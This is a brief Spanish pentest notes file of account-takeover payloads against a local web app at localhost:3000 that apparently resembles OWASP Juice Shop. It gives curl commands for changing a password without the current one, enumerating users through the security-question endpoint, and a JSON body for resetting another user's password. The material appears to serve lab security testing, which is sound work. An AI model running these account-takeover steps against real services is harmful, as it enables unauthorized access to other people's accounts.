# Payloads — account-takeover

```bash
BASE=http://localhost:3000; H="Authorization: Bearer $TA"
cambiar(){ curl -s -o /dev/null -w '%{http_code}\n' -G "$BASE/rest/user/change-password" -H "$H" "$@"; }
```

## Cambio sin contraseña actual (cuenta A)
```bash
cambiar --data-urlencode current=incorrecta --data-urlencode "new=$NUEVA" --data-urlencode "repeat=$NUEVA"  # control: 401
cambiar --data-urlencode "new=$NUEVA" --data-urlencode "repeat=$NUEVA"                                      # bug: 200
```
Restaura la contraseña y actualiza `creds.md`.

## Enumeración de usuarios
```bash
for e in "$EMAIL_A" noexiste@lab.local; do
  curl -sG "$BASE/rest/user/security-question" --data-urlencode "email=$e"; echo
done
```
`{}` = no existe; con `question` = existe.

## Reset de B conociendo la respuesta
```json
{"email":"<B>","answer":"<respuesta de B>","new":"<nueva>","repeat":"<nueva>"}
```
